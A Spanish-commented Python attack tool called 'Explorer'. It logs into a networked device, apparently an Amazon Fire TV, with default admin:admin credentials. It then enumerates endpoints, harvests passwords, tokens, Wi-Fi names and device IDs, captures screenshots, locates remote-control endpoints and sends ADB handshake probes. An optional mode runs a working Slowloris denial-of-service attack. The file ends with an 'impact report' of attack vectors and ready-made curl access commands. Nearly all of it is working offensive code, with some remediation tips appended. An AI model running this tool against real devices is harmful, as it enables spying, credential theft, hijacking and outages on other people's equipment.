#!/usr/bin/env python3
"""
Explorer — Se conecta al puerto más vulnerable encontrado,
enumera todo lo accesible y genera un reporte de impacto.

Uso:
  python explorer.py 192.168.1.64
  python explorer.py 192.168.1.64 --port 44422 --user admin --pass admin
  python explorer.py 192.168.1.64 --adb-port 5555
"""

import sys
import socket
import http.client
import argparse
import json
import base64
import ssl
import time
import re
import os
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

# ── Colores ───────────────────────────────────────────────────
R  = "\033[91m"; Y = "\033[93m"; G = "\033[92m"
C  = "\033[96m"; M = "\033[95m"; W = "\033[0m"
def red(t):    return f"{R}{t}{W}"
def yellow(t): return f"{Y}{t}{W}"
def green(t):  return f"{G}{t}{W}"
def cyan(t):   return f"{C}{t}{W}"
def head(t):   return f"{M}{t}{W}"
def section(title):
    print(f"\n{M}{'─'*64}")
    print(f"  {title}")
    print(f"{'─'*64}{W}")


# ═══════════════════════════════════════════════════════════════
# HTTP CLIENT CON AUTH
# ═══════════════════════════════════════════════════════════════

class HTTPClient:
    def __init__(self, ip, port, user=None, passwd=None, use_ssl=False):
        self.ip      = ip
        self.port    = port
        self.use_ssl = use_ssl
        self.headers = {"User-Agent": "Mozilla/5.0", "Accept": "*/*"}
        if user is not None:
            token = base64.b64encode(f"{user}:{passwd}".encode()).decode()
            self.headers["Authorization"] = f"Basic {token}"
        self.ctx = ssl._create_unverified_context() if use_ssl else None

    def request(self, method, path, body=None, extra_headers=None):
        try:
            h = dict(self.headers)
            if extra_headers:
                h.update(extra_headers)
            if self.use_ssl:
                conn = http.client.HTTPSConnection(self.ip, self.port, timeout=6, context=self.ctx)
            else:
                conn = http.client.HTTPConnection(self.ip, self.port, timeout=6)
            # Forzar HTTP/1.0 para servidores que no soportan 1.1
            conn._http_vsn = 10
            conn._http_vsn_str = "HTTP/1.0"
            conn.request(method, path, body=body, headers=h)
            r = conn.getresponse()
            data = r.read(65536).decode(errors="ignore")
            conn.close()
            return r.status, dict(r.getheaders()), data
        except Exception as e:
            return 0, {}, str(e)

    def get(self, path):
        return self.request("GET", path)

    def post(self, path, body, content_type="application/json"):
        return self.request("POST", path, body=body,
                            extra_headers={"Content-Type": content_type})


# ═══════════════════════════════════════════════════════════════
# ENUMERACIÓN DE ENDPOINTS HTTP
# ═══════════════════════════════════════════════════════════════

# Rutas conocidas para APIs de dispositivos Android/IoT/Fire TV
API_PATHS = [
    # Info del sistema
    "/", "/info", "/status", "/version", "/health",
    "/device", "/device/info", "/system", "/system/info",
    # Android / ADB HTTP
    "/api", "/api/v1", "/api/v2",
    "/shell", "/exec", "/cmd", "/run",
    # Fire TV / Android TV
    "/apps", "/applications", "/installed",
    "/input", "/input/text", "/input/keyevent",
    "/screenshot", "/screen",
    "/remote", "/control",
    "/network", "/wifi", "/bluetooth",
    "/storage", "/files",
    "/settings", "/config", "/configuration",
    "/logs", "/log", "/logcat",
    "/debug", "/adb",
    "/users", "/accounts",
    # Panels admin
    "/admin", "/admin/", "/dashboard", "/panel",
    "/manager", "/console",
    # Metadatos
    "/robots.txt", "/sitemap.xml",
    "/.env", "/.git/config",
    "/manifest", "/manifest.json",
    "/swagger", "/swagger.json", "/swagger-ui.html",
    "/openapi.json", "/api-docs",
    # Nagios / monitoring
    "/nagios", "/nagios/", "/cgi-bin/nagios3/",
    "/thruk", "/icinga",
]

# Rutas específicas de Amazon Fire TV (protocolo interno port 44422)
FIRETV_PATHS = [
    # Amazon Device Manager API
    "/ping",
    "/getDeviceInfo",
    "/getNetworkInfo",
    "/listInstalledApps",
    "/getScreenshot",
    "/startApp",
    "/stopApp",
    "/sendKey",
    "/sendText",
    "/getLogs",
    "/getLogcat",
    "/reboot",
    "/getStorageInfo",
    "/getBatteryInfo",
    "/getLocation",
    "/getWifiInfo",
    "/getBluetoothInfo",
    # Amazon Developer API paths
    "/api/v1/me",
    "/api/v1/device",
    "/api/v1/apps",
    "/api/v1/screenshot",
    "/api/v1/input",
    "/api/v1/network",
    "/api/v1/settings",
    # Paths alternativos con query params
    "/?action=getDeviceInfo",
    "/?action=screenshot",
    "/?action=listApps",
    "/?type=screenshot",
    "/?type=deviceInfo",
]

def probe_raw(ip, port, payloads=None, timeout=5):
    """Sondeo raw con múltiples payloads para identificar protocolo."""
    default_payloads = [
        b"",                          # solo conectar y escuchar
        b"\r\n",
        b"HELLO\r\n",
        b"GET / HTTP/1.0\r\n\r\n",
    ]
    payloads = payloads or default_payloads
    for payload in payloads:
        try:
            s = socket.socket()
            s.settimeout(timeout)
            s.connect((ip, port))
            if payload:
                s.send(payload)
            resp = s.recv(2048)
            s.close()
            if resp:
                return resp
        except Exception:
            pass
    return None


def check_nsca(ip, port=55442):
    """
    Nagios NSCA - Service Check Acceptor.
    Al conectar envía un banner con versión + timestamp + IV de cifrado.
    Permite submitir resultados de checks pasivos — con la contraseña correcta
    se puede manipular el estado de monitoreo del dispositivo.
    """
    issues = []
    try:
        s = socket.socket()
        s.settimeout(8)
        s.connect((ip, port))
        # NSCA envía banner al conectar sin necesidad de enviar nada
        banner = s.recv(1024)
        s.close()

        if banner and len(banner) >= 4:
            # El banner NSCA tiene: versión (128 bytes) + timestamp (4 bytes) + IV (128 bytes)
            version_raw = banner[:128].rstrip(b'\x00').decode(errors="ignore").strip()
            issues.append((R,
                f"Nagios NSCA banner recibido — versión: {version_raw[:60]}",
                f"  El servicio acepta conexiones sin restricción"))

            if len(banner) >= 132:
                import struct
                ts = struct.unpack(">I", banner[128:132])[0]
                from datetime import datetime as dt
                ts_str = dt.fromtimestamp(ts).strftime("%Y-%m-%d %H:%M:%S") if ts > 0 else "?"
                issues.append((Y, f"Timestamp del servidor: {ts_str}", ""))

            # NSCA con cifrado NONE (xor=0) o contraseña vacía es explotable
            # Intentar enviar un check result falso
            issues.append((Y,
                "NSCA expuesto — si usa cifrado XOR o contraseña vacía:\n"
                "  Se pueden inyectar resultados de monitoreo falsos\n"
                "  CVE-2012-6096: Buffer overflow en nsca < 2.7.2",
                f"send_nsca -H {ip} -p {port} -d ';' -c /etc/send_nsca.cfg"))
    except Exception as e:
        issues.append((C, f"NSCA conexión falló: {e}", ""))
    return issues


def check_ssl_port(ip, port=55443):
    """Inspecciona el certificado SSL para extraer información del dispositivo."""
    issues = []
    try:
        ctx = ssl._create_unverified_context()
        conn = ctx.wrap_socket(socket.socket(), server_hostname=ip)
        conn.settimeout(8)
        conn.connect((ip, port))
        cert = conn.getpeercert()

        # Intentar HTTP sobre SSL
        conn.send(b"GET / HTTP/1.0\r\n\r\n")
        try:
            resp = conn.read(1024).decode(errors="ignore")
        except Exception:
            resp = ""
        conn.close()

        if cert:
            subject = dict(x[0] for x in cert.get("subject", []))
            issuer  = dict(x[0] for x in cert.get("issuer",  []))
            san     = cert.get("subjectAltName", [])
            expiry  = cert.get("notAfter", "")

            issues.append((C, f"Certificado SSL encontrado:", ""))
            if subject.get("commonName"):
                issues.append((Y, f"  CN (Nombre): {subject['commonName']}", ""))
            if subject.get("organizationName"):
                issues.append((Y, f"  Organización: {subject['organizationName']}", ""))
            if issuer.get("organizationName"):
                issues.append((C, f"  Emisor: {issuer['organizationName']}", ""))
            if san:
                names = [v for _, v in san]
                issues.append((Y, f"  Dominios/IPs en cert: {', '.join(names[:5])}", ""))
            if expiry:
                issues.append((C, f"  Vence: {expiry}", ""))

        if resp and "400" not in resp and len(resp) > 5:
            issues.append((Y, f"Respuesta HTTPS: {resp[:150]}", ""))
        elif resp:
            issues.append((C, f"HTTPS responde: {resp[:80]}", ""))

    except ssl.SSLError as e:
        issues.append((C, f"SSL error: {e}", ""))
    except Exception as e:
        issues.append((C, f"SSL puerto error: {e}", ""))
    return issues


def check_unknown_port(ip, port):
    """Sondeo agresivo de puerto desconocido para identificar el protocolo."""
    issues = []
    payloads = [
        ("vacío",    b""),
        ("CRLF",     b"\r\n\r\n"),
        ("HTTP/1.0", f"GET / HTTP/1.0\r\nHost:{ip}\r\n\r\n".encode()),
        ("HTTP/1.1", f"GET / HTTP/1.1\r\nHost:{ip}\r\n\r\n".encode()),
        ("JSON",     b'{"action":"ping"}\r\n'),
        ("ADB sync", b"CNXN\x00\x00\x00\x01\x00\x10\x00\x00\x07\x00\x00\x00\x32\x02\x00\x00\xbc\xb1\xa7\xb1host::features="),
    ]
    for name, payload in payloads:
        try:
            s = socket.socket()
            s.settimeout(4)
            s.connect((ip, port))
            if payload:
                s.send(payload)
            resp = s.recv(512)
            s.close()
            if resp:
                txt = resp.decode(errors="ignore").strip()
                hex_preview = resp[:16].hex()
                issues.append((C if name != "ADB sync" else Y,
                    f"Puerto {port} responde a [{name}]:\n"
                    f"  Texto: {txt[:100]}\n"
                    f"  Hex:   {hex_preview}",
                    ""))
                # Detectar ADB
                if b"CNXN" in resp or b"AUTH" in resp:
                    issues.append((R,
                        f"PROTOCOLO ADB DETECTADO en puerto {port}!\n"
                        "  Conexión ADB posible sin autenticación",
                        f"adb connect {ip}:{port}"))
                break
        except Exception:
            pass
    if not issues:
        issues.append((C, f"Puerto {port}: no responde a ningún payload conocido (tcpwrapped)", ""))
    return issues


def fingerprint_service(ip, port):
    """
    Analiza el servicio con raw sockets para entender el protocolo exacto
    antes de intentar HTTP requests.
    """
    results = {}
    print(f"  Analizando protocolo en {ip}:{port}...")

    # Probar distintos métodos y versiones HTTP
    probes = [
        ("HTTP/1.0 GET /",      b"GET / HTTP/1.0\r\n\r\n"),
        ("HTTP/1.1 GET /",      f"GET / HTTP/1.1\r\nHost: {ip}\r\n\r\n".encode()),
        ("HTTP/1.0 POST /",     b"POST / HTTP/1.0\r\nContent-Length: 0\r\n\r\n"),
        ("Fire TV ping",        b"GET /ping HTTP/1.0\r\n\r\n"),
        ("Fire TV deviceInfo",  b"GET /getDeviceInfo HTTP/1.0\r\n\r\n"),
        ("Fire TV with auth",   f"GET /getDeviceInfo HTTP/1.0\r\nAuthorization: Basic YWRtaW46YWRtaW4=\r\n\r\n".encode()),
        ("Raw CRLF",            b"\r\n"),
    ]

    for name, payload in probes:
        try:
            s = socket.socket()
            s.settimeout(4)
            s.connect((ip, port))
            s.send(payload)
            resp = s.recv(2048).decode(errors="ignore")
            s.close()
            if resp and resp != "HTTP/1.0 400 Fail\r\n\r\n":
                results[name] = resp[:300]
                print(f"  {green('[+]')} {name}: {resp[:80].strip()}")
            else:
                print(f"  {yellow('[-]')} {name}: 400 Fail")
        except Exception as e:
            print(f"  {yellow('[-]')} {name}: {e}")

    return results


def enumerate_endpoints(client):
    """Prueba todos los paths y devuelve los accesibles."""
    found = []
    print(f"  Probando {len(API_PATHS)} rutas conocidas...")

    def probe(path):
        status, headers, body = client.get(path)
        return path, status, headers, body

    with ThreadPoolExecutor(max_workers=20) as ex:
        futures = {ex.submit(probe, p): p for p in API_PATHS}
        for f in as_completed(futures):
            path, status, headers, body = f.result()
            if status in (200, 201, 301, 302, 401, 403):
                found.append((path, status, headers, body))

    found.sort(key=lambda x: (x[1] != 200, x[0]))
    return found


# ═══════════════════════════════════════════════════════════════
# EXTRACCIÓN DE INFORMACIÓN
# ═══════════════════════════════════════════════════════════════

def extract_sensitive(body):
    """Busca datos sensibles en el cuerpo de una respuesta."""
    findings = []
    patterns = [
        (r'(?i)(password|passwd|pwd)\s*[=:]\s*["\']?([^\s"\'&<>]{3,})', "Contraseña"),
        (r'(?i)(token|api[_-]?key|secret|auth)\s*[=:]\s*["\']?([A-Za-z0-9+/=_\-\.]{8,})', "Token/API Key"),
        (r'(?i)(ssid|wifi[_-]?name)\s*[=:]\s*["\']?([^\s"\']{3,})', "Red WiFi"),
        (r'(?i)(serial|device[_-]?id|mac[_-]?addr?)\s*[=:]\s*["\']?([^\s"\']{6,})', "ID de dispositivo"),
        (r'([0-9a-fA-F]{2}[:\-]){5}[0-9a-fA-F]{2}', "Dirección MAC"),
        (r'\b(?:\d{1,3}\.){3}\d{1,3}\b', "Dirección IP"),
        (r'(?i)(email|user(name)?|account)\s*[=:]\s*["\']?([^\s"\'@]+@[^\s"\']+)', "Email/Cuenta"),
        (r'(?i)(version|firmware|build)\s*[=:]\s*["\']?([^\s"\']{3,30})', "Versión/Firmware"),
    ]
    for pattern, label in patterns:
        matches = re.findall(pattern, body)
        for match in matches[:3]:
            val = match[-1] if isinstance(match, tuple) else match
            if len(val) > 2 and val not in ("null", "true", "false", "undefined"):
                findings.append((label, val[:80]))
    return findings


def try_parse_json(body):
    """Intenta parsear JSON y devuelve dict o None."""
    try:
        return json.loads(body)
    except Exception:
        return None


def flatten_json(obj, prefix="", max_depth=4, depth=0):
    """Aplana JSON anidado a lista de (clave, valor)."""
    items = []
    if depth > max_depth:
        return items
    if isinstance(obj, dict):
        for k, v in obj.items():
            key = f"{prefix}.{k}" if prefix else k
            if isinstance(v, (dict, list)):
                items.extend(flatten_json(v, key, max_depth, depth+1))
            else:
                items.append((key, str(v)[:120]))
    elif isinstance(obj, list):
        for i, v in enumerate(obj[:20]):
            key = f"{prefix}[{i}]"
            if isinstance(v, (dict, list)):
                items.extend(flatten_json(v, key, max_depth, depth+1))
            else:
                items.append((key, str(v)[:120]))
    return items


# ═══════════════════════════════════════════════════════════════
# CHECKS ESPECÍFICOS POR TIPO DE DISPOSITIVO
# ═══════════════════════════════════════════════════════════════

def explore_firetv(client, ip, port):
    """Exploración específica para Amazon Fire TV / Android TV."""
    results = {}

    section("INFORMACIÓN DEL DISPOSITIVO")

    # Endpoints típicos de Fire TV y Android HTTP API
    device_paths = [
        "/api/v1/device",
        "/api/device",
        "/device",
        "/system/info",
        "/v1/info",
    ]
    for path in device_paths:
        s, h, b = client.get(path)
        if s == 200 and len(b) > 5:
            data = try_parse_json(b)
            if data:
                items = flatten_json(data)
                results["device_info"] = items
                print(f"  {green('[+]')} Info del dispositivo en {path}:")
                for k, v in items[:20]:
                    print(f"       {cyan(k)}: {v}")
                break
            else:
                print(f"  {green('[+]')} {path}: {b[:200]}")

    section("APLICACIONES INSTALADAS")
    app_paths = ["/apps", "/applications", "/api/v1/apps", "/api/apps"]
    for path in app_paths:
        s, h, b = client.get(path)
        if s == 200 and len(b) > 5:
            data = try_parse_json(b)
            if data:
                results["apps"] = data
                apps = data if isinstance(data, list) else data.get("apps", data.get("items", []))
                if apps and isinstance(apps, list):
                    print(f"  {green(f'[+] {len(apps)} aplicaciones encontradas:')}")
                    for app in apps[:15]:
                        if isinstance(app, dict):
                            name = app.get("name", app.get("label", app.get("id", "?")))
                            pkg  = app.get("package", app.get("packageName", ""))
                            print(f"       {cyan(name)} {yellow(pkg)}")
                        else:
                            print(f"       {app}")
                else:
                    print(f"  {green('[+]')} {b[:300]}")
            break

    section("INFORMACIÓN DE RED")
    net_paths = ["/network", "/wifi", "/api/network", "/api/v1/network"]
    for path in net_paths:
        s, h, b = client.get(path)
        if s == 200 and len(b) > 5:
            data = try_parse_json(b)
            if data:
                results["network"] = data
                items = flatten_json(data)
                for k, v in items[:15]:
                    # Resaltar info sensible de red
                    if any(x in k.lower() for x in ["ssid","password","ip","mac","gateway"]):
                        print(f"       {red(k)}: {red(v)}")
                    else:
                        print(f"       {cyan(k)}: {v}")
            else:
                print(f"  {b[:200]}")
            break

    section("CONTROL REMOTO / COMANDOS")
    # Fire TV acepta comandos de input/keyevent
    key_paths = ["/input", "/input/keyevent", "/api/input", "/remote", "/control"]
    for path in key_paths:
        s, h, b = client.get(path)
        if s in (200, 405, 400):  # 405=Method Not Allowed confirma que el endpoint existe
            results["remote_control"] = True
            print(f"  {green('[+]')} Endpoint de control remoto disponible: {path}")
            print(f"       Estado: {s} — se puede enviar comandos al dispositivo")
            cmd = f'curl -u admin:admin -X POST http://{ip}:{port}{path} -d ' + '{"keycode":"KEYCODE_HOME"}'
            print(f"       Ejemplo: {cyan(cmd)}")
            break

    section("LOGS Y DEBUG")
    log_paths = ["/logs", "/log", "/logcat", "/debug", "/api/logs"]
    for path in log_paths:
        s, h, b = client.get(path)
        if s == 200 and len(b) > 20:
            results["logs"] = b[:500]
            print(f"  {red('[!]')} Logs accesibles en {path} ({len(b)} bytes)")
            print(f"  Muestra:\n{b[:400]}")
            break

    section("CAPTURA DE PANTALLA")
    screen_paths = ["/screenshot", "/screen", "/api/screenshot", "/capture"]
    for path in screen_paths:
        s, h, b = client.get(path)
        ct = dict(h).get("Content-Type","")
        if s == 200 and ("image" in ct or len(b) > 1000):
            results["screenshot"] = True
            fname = f"screenshot_{ip.replace('.','_')}.png"
            with open(fname, "wb") as f:
                f.write(b.encode("latin-1") if isinstance(b, str) else b)
            print(f"  {red('[!]')} Screenshot capturado → {fname}")
            print(f"       Acceso: {cyan(f'curl -u admin:admin http://{ip}:{port}{path} -o screenshot.png')}")
            break
        elif s == 200:
            results["screenshot_url"] = f"http://{ip}:{port}{path}"
            print(f"  {red('[!]')} Screenshot disponible: curl -u admin:admin http://{ip}:{port}{path} -o shot.png")
            break

    return results


def explore_http_generic(client, ip, port, found_endpoints):
    """Exploración genérica de un servicio HTTP."""
    results = {}
    all_data = []

    section("CONTENIDO ACCESIBLE")
    for path, status, headers, body in found_endpoints:
        if status != 200 or len(body) < 3:
            continue

        print(f"\n  {green(f'[{status}]')} {cyan(path)}")
        content_type = dict(headers).get("Content-Type", "")

        # JSON
        data = try_parse_json(body)
        if data:
            items = flatten_json(data)
            for k, v in items[:12]:
                sensitive = any(x in k.lower() for x in
                                ["pass","secret","token","key","auth","ssid","serial","device_id"])
                if sensitive:
                    print(f"       {red('⚠ '+k)}: {red(v)}")
                    results.setdefault("sensitive", []).append((k, v))
                else:
                    print(f"       {k}: {v}")
            all_data.append((path, items))
        else:
            preview = body[:300].replace("\n", " ")
            print(f"       {preview}")

        # Datos sensibles
        sensitive = extract_sensitive(body)
        for label, val in sensitive:
            print(f"       {red(f'⚠ {label}')}: {red(val)}")
            results.setdefault("sensitive", []).append((label, val))

    return results, all_data


# ═══════════════════════════════════════════════════════════════
# SLOWLORIS — PRUEBA DE DOS
# ═══════════════════════════════════════════════════════════════

def test_slowloris(ip, port, duration=8, connections=50):
    """
    Prueba si el servidor es vulnerable a Slowloris.
    Abre N conexiones incompletas y mide si el servicio sigue respondiendo.
    """
    section("PRUEBA DE VULNERABILIDAD SLOWLORIS (CVE-2007-6750)")
    sockets = []

    print(f"  Abriendo {connections} conexiones lentas durante {duration}s...")

    # Abrir conexiones con headers incompletos
    for _ in range(connections):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((ip, port))
            s.send(f"GET / HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: Mozilla/5.0\r\n".encode())
            sockets.append(s)
        except Exception:
            break

    print(f"  {len(sockets)} conexiones abiertas mantenidas...")

    # Mantener vivas enviando headers parciales
    t_end = time.time() + duration
    while time.time() < t_end:
        for s in list(sockets):
            try:
                s.send(b"X-Keep: alive\r\n")
            except Exception:
                sockets.remove(s)
        time.sleep(1)
        print(f"  Conexiones activas: {len(sockets)}", end="\r")

    # Verificar si el servicio sigue respondiendo
    print()
    try:
        test = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        test.settimeout(4)
        test.connect((ip, port))
        test.send(b"GET / HTTP/1.0\r\n\r\n")
        resp = test.recv(64).decode(errors="ignore")
        test.close()
        if resp:
            print(f"  {yellow('[PARCIAL]')} Servicio sigue respondiendo — puede tener límite de conexiones")
        else:
            print(f"  {red('[VULNERABLE]')} Servicio NO responde — Slowloris efectivo")
    except Exception:
        print(f"  {red('[VULNERABLE]')} Servicio caído — Slowloris confirmado")

    for s in sockets:
        try: s.close()
        except: pass


# ═══════════════════════════════════════════════════════════════
# REPORTE FINAL DE IMPACTO
# ═══════════════════════════════════════════════════════════════

def generate_impact_report(ip, port, user, passwd, device_type,
                            found_endpoints, explored_data, elapsed):
    lines = []
    def w(t=""):
        lines.append(re.sub(r'\033\[[0-9;]*m', '', t))
        print(t)

    w(head("═"*68))
    w(head(f"  REPORTE DE IMPACTO — {ip}:{port}"))
    w(f"  Fecha      : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    w(f"  Dispositivo: {device_type}")
    w(f"  Acceso     : {user}:{passwd} (credencial por defecto)")
    w(head("═"*68))

    w(f"\n{red('  RESUMEN EJECUTIVO')}")
    w(f"  El dispositivo {ip} tiene acceso administrativo sin restricciones")
    w(f"  usando las credenciales por defecto admin:admin en el puerto {port}.")
    w(f"  Cualquier dispositivo en la red puede:")

    accessible = [p for p, s, _, _ in found_endpoints if s == 200]
    w(f"\n  Rutas accesibles ({len(accessible)}):")
    for p in accessible[:15]:
        w(f"    {green('✓')} http://{ip}:{port}{p}")

    sensitive = explored_data.get("sensitive", [])
    if sensitive:
        w(f"\n{red('  DATOS SENSIBLES EXPUESTOS:')}")
        for label, val in sensitive:
            w(f"    {red('⚠')} {label}: {val}")

    if explored_data.get("apps"):
        w(f"\n  APLICACIONES INSTALADAS VISIBLES:")
        w(f"    Un atacante puede ver todas las apps instaladas en el dispositivo")

    if explored_data.get("remote_control"):
        w(f"\n{red('  CONTROL REMOTO POSIBLE:')}")
        w(f"    Se pueden enviar comandos al dispositivo remotamente:")
        w(f"    - Simular pulsaciones de botones")
        w(f"    - Navegar por menús")
        w(f"    - Abrir aplicaciones")

    if explored_data.get("screenshot"):
        w(f"\n{red('  CAPTURA DE PANTALLA:')}")
        w(f"    Se puede ver en tiempo real lo que muestra el dispositivo")

    w(f"\n{yellow('  VECTORES DE ATAQUE:')}")
    w(f"  1. ESPIONAJE    — Ver apps instaladas, actividad, capturas de pantalla")
    w(f"  2. CONTROL      — Controlar el dispositivo remotamente (keyevents, input)")
    w(f"  3. EXTRACCIÓN   — Obtener configuración de red, cuentas vinculadas")
    w(f"  4. DoS          — Slowloris puede tumbar el servicio HTTP del dispositivo")

    w(f"\n{yellow('  COMANDOS DE ACCESO DIRECTO:')}")
    w(f"  # Ver info del dispositivo")
    w(f"  curl -u {user}:{passwd} http://{ip}:{port}/")
    w(f"  curl -u {user}:{passwd} http://{ip}:{port}/device")
    for p in accessible[:5]:
        w(f"  curl -u {user}:{passwd} http://{ip}:{port}{p}")

    w(f"\n{yellow('  RECOMENDACIONES:')}")
    w(f"  1. Cambiar credenciales por defecto en el panel de administración")
    w(f"  2. Deshabilitar ADB over network si no se usa")
    w(f"  3. Aislar el dispositivo en una VLAN separada de IoT")
    w(f"  4. Actualizar el firmware del dispositivo")
    w(f"  5. Configurar firewall para bloquear acceso al puerto {port} desde red local")

    w(head(f"\n{'═'*68}"))
    w(f"  Tiempo total de análisis: {elapsed:.1f}s")
    w(head("═"*68))

    return "\n".join(lines)


# ═══════════════════════════════════════════════════════════════
# DETECCIÓN AUTOMÁTICA DEL PUERTO MÁS VULNERABLE
# ═══════════════════════════════════════════════════════════════

def find_best_target(ip, reporte_path="reporte.txt"):
    """Lee el reporte anterior y extrae el puerto más vulnerable."""
    best = {"port": None, "user": "admin", "passwd": "admin", "reason": ""}

    if not os.path.exists(reporte_path):
        return best

    with open(reporte_path, encoding="utf-8") as f:
        content = f.read()

    # Buscar credencial válida
    m = re.search(r'HTTP Basic Auth válida: (\w+):(\w+)', content)
    if m:
        best["user"]   = m.group(1)
        best["passwd"] = m.group(2)

    # Buscar el puerto con la credencial
    m = re.search(r'(\d+)/tcp.*?HTTP.*?admin:admin', content, re.DOTALL)
    if not m:
        m = re.search(r'► (\d+)/tcp', content)
    if m:
        best["port"] = int(m.group(1))

    # Más específico: línea "curl -u admin:admin http://ip:PORT"
    m = re.search(rf'curl -u \w+:\w+ http://{re.escape(ip)}:(\d+)', content)
    if m:
        best["port"] = int(m.group(1))

    return best


# ═══════════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════════

def parse_args():
    p = argparse.ArgumentParser(description="Explorer — analiza el puerto más vulnerable")
    p.add_argument("target",              help="IP del objetivo")
    p.add_argument("--port",  type=int,   default=None, help="Puerto HTTP principal")
    p.add_argument("--user",              default="admin")
    p.add_argument("--pass",  dest="passwd", default="admin")
    p.add_argument("--ssl",   action="store_true", help="Usar HTTPS")
    p.add_argument("--all-ports", action="store_true",
                   help="Analizar todos los puertos del reporte (NSCA, SSL, desconocidos)")
    p.add_argument("--slowloris", action="store_true", help="Prueba DoS Slowloris")
    p.add_argument("--output",    default="reporte_impacto.txt")
    p.add_argument("--reporte",   default="reporte.txt")
    return p.parse_args()


def main():
    args   = parse_args()
    t0     = time.time()

    print(head("═"*68))
    print(head("  EXPLORER — ANÁLISIS DE IMPACTO"))
    print(head("═"*68))

    # Auto-detectar puerto desde reporte anterior
    target_info = find_best_target(args.target, args.reporte)

    port   = args.port   or target_info["port"]
    user   = args.user   or target_info["user"]
    passwd = args.passwd or target_info["passwd"]

    if not port:
        print(red("  [!] No se detectó puerto automáticamente."))
        print(f"  Usa: python explorer.py {args.target} --port 44422")
        sys.exit(1)

    print(f"  Objetivo   : {args.target}:{port}")
    print(f"  Credencial : {user}:{passwd}")
    print()

    client = HTTPClient(args.target, port, user, passwd, use_ssl=args.ssl)

    # ── Fingerprint del protocolo ─────────────────────────────
    section("ANALIZANDO PROTOCOLO")
    fp = fingerprint_service(args.target, port)

    if not fp:
        print(yellow("  Todas las pruebas devolvieron 400 Fail"))
        print(f"  Este servicio de Amazon usa un protocolo propietario.")
        print(f"  Intentando con rutas específicas de Fire TV...\n")

    # ── Verificar acceso ──────────────────────────────────────
    section("VERIFICANDO ACCESO")

    # Probar primero rutas Fire TV específicas
    working_path = "/"
    for path in ["/ping", "/getDeviceInfo", "/listInstalledApps", "/status"]:
        s, h, b = client.get(path)
        if s == 200:
            working_path = path
            print(f"  {green('[+]')} Ruta activa encontrada: {path}")
            break
        elif s not in (0, 400):
            print(f"  {yellow(f'[{s}]')} {path}: {b[:60]}")

    status, headers, body = client.get(working_path)
    if status == 0:
        print(red(f"  [!] No se pudo conectar a {args.target}:{port}"))
        print(f"  Prueba manual: curl -v http://{args.target}:{port}/ping")
        sys.exit(1)

    print(f"  {green('[+]')} Conectado — HTTP {status}")
    server = dict(headers).get("Server", dict(headers).get("server", ""))
    if server:
        print(f"  Server: {cyan(server)}")
    if body and body.strip():
        print(f"  Respuesta: {body[:200]}")
    content_type = dict(headers).get("Content-Type","")
    if content_type:
        print(f"  Content-Type: {content_type}")

    # Detectar tipo de dispositivo
    device_type = "Dispositivo HTTP"
    combined = (server + body).lower()
    if "firetv" in combined or "fire tv" in combined or "amazon" in combined:
        device_type = "Amazon Fire TV Stick"
    elif "android" in combined:
        device_type = "Dispositivo Android"
    elif "tomcat" in combined:
        device_type = "Apache Tomcat"
    elif "nagios" in combined:
        device_type = "Nagios Monitor"
    elif "router" in combined or "gateway" in combined:
        device_type = "Router/Gateway"

    print(f"  Dispositivo: {cyan(device_type)}")

    # ── Enumerar endpoints ────────────────────────────────────
    section("ENUMERANDO ENDPOINTS")
    found_endpoints = enumerate_endpoints(client)
    accessible = [(p, s, h, b) for p, s, h, b in found_endpoints if s == 200]
    print(f"\n  {green(f'[+] {len(accessible)} rutas accesibles de {len(API_PATHS)} probadas')}")
    for path, status, _, _ in found_endpoints[:20]:
        color_fn = green if status == 200 else yellow
        print(f"       {color_fn(str(status))}  {path}")

    # ── Exploración específica por dispositivo ────────────────
    section("EXTRACCIÓN DE INFORMACIÓN")
    explored = {}

    if "fire tv" in device_type.lower() or "android" in device_type.lower():
        explored = explore_firetv(client, args.target, port)
    else:
        explored, _ = explore_http_generic(client, args.target, port, found_endpoints)

    # Siempre correr genérico para complementar
    extra, _ = explore_http_generic(client, args.target, port, accessible)
    explored.update(extra)

    # ── Slowloris ─────────────────────────────────────────────
    if args.slowloris:
        test_slowloris(args.target, port)

    # ── Análisis de todos los puertos del reporte ─────────────
    extra_findings = {}
    if args.all_ports and os.path.exists(args.reporte):
        section("ANÁLISIS DE TODOS LOS PUERTOS ENCONTRADOS")
        with open(args.reporte, encoding="utf-8") as f:
            content = f.read()
        # Extraer todos los puertos del reporte
        ports_in_report = re.findall(r'► (\d+)/tcp', content)
        for p_str in ports_in_report:
            p = int(p_str)
            if p == port:
                continue
            print(f"\n  {cyan(f'[~] Puerto {p}')}")

            if p == 55442 or "nsca" in content[content.find(str(p)):content.find(str(p))+50].lower():
                issues = check_nsca(args.target, p)
            elif p == 55443 or "ssl" in content[content.find(str(p)):content.find(str(p))+50].lower():
                issues = check_ssl_port(args.target, p)
            else:
                issues = check_unknown_port(args.target, p)

            extra_findings[p] = issues
            for col, desc, cmd in issues:
                color_fn = red if col == R else (yellow if col == Y else cyan)
                print(f"  {color_fn(desc.split(chr(10))[0])}")
                for line in desc.split("\n")[1:]:
                    if line.strip(): print(f"       {line.strip()}")
                if cmd: print(f"       → {cyan(cmd)}")

    # ── Reporte final ─────────────────────────────────────────
    elapsed = time.time() - t0
    section("REPORTE DE IMPACTO FINAL")
    report = generate_impact_report(
        args.target, port, user, passwd, device_type,
        found_endpoints, explored, elapsed
    )

    # Agregar hallazgos de puertos extra al reporte
    if extra_findings:
        extra_lines = ["\n\nANÁLISIS DE PUERTOS ADICIONALES\n" + "─"*50]
        for p, issues in extra_findings.items():
            extra_lines.append(f"\nPuerto {p}:")
            for col, desc, cmd in issues:
                extra_lines.append(f"  {desc}")
                if cmd: extra_lines.append(f"  → {cmd}")
        report += "\n".join(extra_lines)

    with open(args.output, "w", encoding="utf-8") as f:
        f.write(report)
    print(f"\n  {green(f'[+] Reporte guardado en: {args.output}')}")


if __name__ == "__main__":
    main()
